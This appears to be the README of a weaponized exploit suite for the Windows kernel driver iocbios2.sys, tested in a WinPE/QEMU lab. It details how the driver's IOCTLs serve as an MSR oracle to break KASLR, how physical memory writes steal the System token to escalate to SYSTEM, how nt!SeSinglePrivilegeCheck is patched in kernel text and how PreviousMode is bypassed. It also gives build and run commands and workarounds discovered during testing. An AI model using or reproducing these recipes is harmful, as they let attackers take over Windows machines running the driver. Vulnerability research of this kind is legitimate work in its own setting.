# Weaponized `iocbios2.sys` exploit suite

## Result

`run21/HAVOC.TXT` (`HAVOC_RESULT.txt`) is a full **failures=0** WinPE/QEMU live run of `ioc_weaponize.exe` against Windows 10 x64 19041.1:

- `0x2488` single-byte OUT to CMOS (`0x3f`: write `0x5a`, read back, restore).
- `0x2444` unrestricted RDMSR oracle → LSTAR/CSTAR KASLR break, GS_BASE/KPCR, KERNEL_GS_BASE user TEB, STAR/FMASK/EFER.
- MCHBAR rebase via PortHelper CF8 latch + `0x2488` CFC byte OUTs (`0x244C` readback verified).
- `0x2450` physical read + `0x2454` physical write against the live System `_EPROCESS.Token` (matched PhysHelper oracle and readback).
- Kernel text physical patch: found `nt!SeSinglePrivilegeCheck` at physical `0x12de4b30`, patched `48 8b c4` → `b0 01 c3` via `0x2454`, verified, restored.
- Live data-only token escalation: created a suspended child with custom SID `S-1-5-21-…-1001`, found its `_EPROCESS` (PA + token via PhysHelper `FINDPROC`), read its token via `0x2450`, overwrote it with the System token via `0x2454`, resumed child → child token user `S-1-5-18`, exit code 0.
- `0x2018` S=0x38 pool-slack leak probe (`oob_last8` shows leaked pool pointers).
- Live PreviousMode gate bypass: KPCR → KPRCB.CurrentThread → KTHREAD.PreviousMode(`+0x232`) = `0x01`, PA `0x574ee2b2`; disabled SeAudit+SeSystemEnvironment (`0x2420` failed err=1314); wrote `PreviousMode=0` via `0x2454`; `0x2420` succeeded (ok=1, err=0) with privileges disabled; restored `PreviousMode=0x01`.
- Final MCHBAR restore verified `0x0000000000000000`.

## Files

- `ioc_weaponize.c` / `ioc_weaponize.exe` — source and mingw-w64 static build.
- `porthelper_fixed.c` / `porthelper_fixed.sys` — test-signed PortHelper with:
  - `PH_IOCTL_PA` moved from `0x921` (METHOD_NEITHER/stale ABI) to `0x930` (METHOD_BUFFERED) and implemented via `MmGetPhysicalAddress` (see caveat below).
- `WEAPONIZATION_PLAYBOOK.md` — complete exploit recipes for all 26-agent findings.
- `run21/HAVOC.TXT` / `HAVOC_RESULT.txt` — canonical full proof log.
- `run*/` — iteration logs (run15-20 show debugging); `run21` is final.

## Build

```sh
x86_64-w64-mingw32-gcc -O2 -static -o ioc_weaponize.exe ioc_weaponize.c -ladvapi32
# fixed oracle driver (test signing):
x86_64-w64-mingw32-gcc -O2 -nostdlib -ffreestanding -mno-red-zone -fno-stack-protector \
  -I/opt/homebrew/Cellar/mingw-w64/14.0.0_3/toolchain-x86_64/x86_64-w64-mingw32/include/ddk \
  -Wl,--subsystem,native -Wl,--entry,DriverEntry -o porthelper_fixed_unsigned.sys porthelper_fixed.c \
  -lntoskrnl -lhal -lgcc -lkernel32
osslsigncode sign -certs ../../certs/testcert.pem -key ../../certs/testkey.pem \
  -n "IOC Test Signer" -h sha256 -in porthelper_fixed_unsigned.sys -out porthelper_fixed.sys
```

## Run

Inject `ioc_weaponize.exe` as `IOCEXP.EXE` and `porthelper_fixed.sys` as `PORTHELP.SYS` into a copy of `../../boot/iocdata_base.raw`, boot `../../../weaponization/dynamic-qemu-runner/build/winpe_exp_crlf.iso` (WinPE runs `X:\ioc\ioc_exp.exe`, loading iocbios2 + PhysHelper + PortHelper, stdout → `HAVOC.TXT` on the FAT disk):

```sh
timeout 900 qemu-system-x86_64 -accel tcg,thread=multi -smp 2 -m 2048 -cpu max -machine pc \
  -drive file=run.raw,format=raw,if=ide,index=0 \
  -cdrom ../dynamic-qemu-runner/build/winpe_exp_crlf.iso \
  -boot d -display none -monitor none -no-reboot -net none \
  -debugcon file:debugcon.log
```

## Operational caveat discovered live

`MmMapIoSpace` can fail (`STATUS_INSUFFICIENT_RESOURCES` / `0xC0000001`) when a mapped physical range contains the active page-table page(s). Evidence: PhysHelper read and `maptest` succeeded at `0x20291000` but failed at CR3 page `0x20292000` and `0x20293000`; `0x2450` windows containing those pages fail with err=31. Consequences:
- A naive `0x2450` VA→PA page-table walk can fail unpredictably. Use `PhysHelper FINDPROC`/`SCAN` on data pages, a helper `MmGetPhysicalAddress` (fixed PortHelper `0x930`), or fall back to short `0x248C`+`0x201C` writes (≤4 GiB) / selector windows avoiding page-table pages.
- `0x2450`/`0x2454` read/write of normal pool/kernel-text pages works (System EPROCESS token, child EPROCESS token, `SeSinglePrivilegeCheck` all passed).
- Original PortHelper `PH_IOCTL_PA` (`0x921`, method bits=1) returned stale/zero or hung because it walked page tables with `MmMapIoSpace`; fixed PortHelper uses `MmGetPhysicalAddress` at method-buffered code `0x930`.
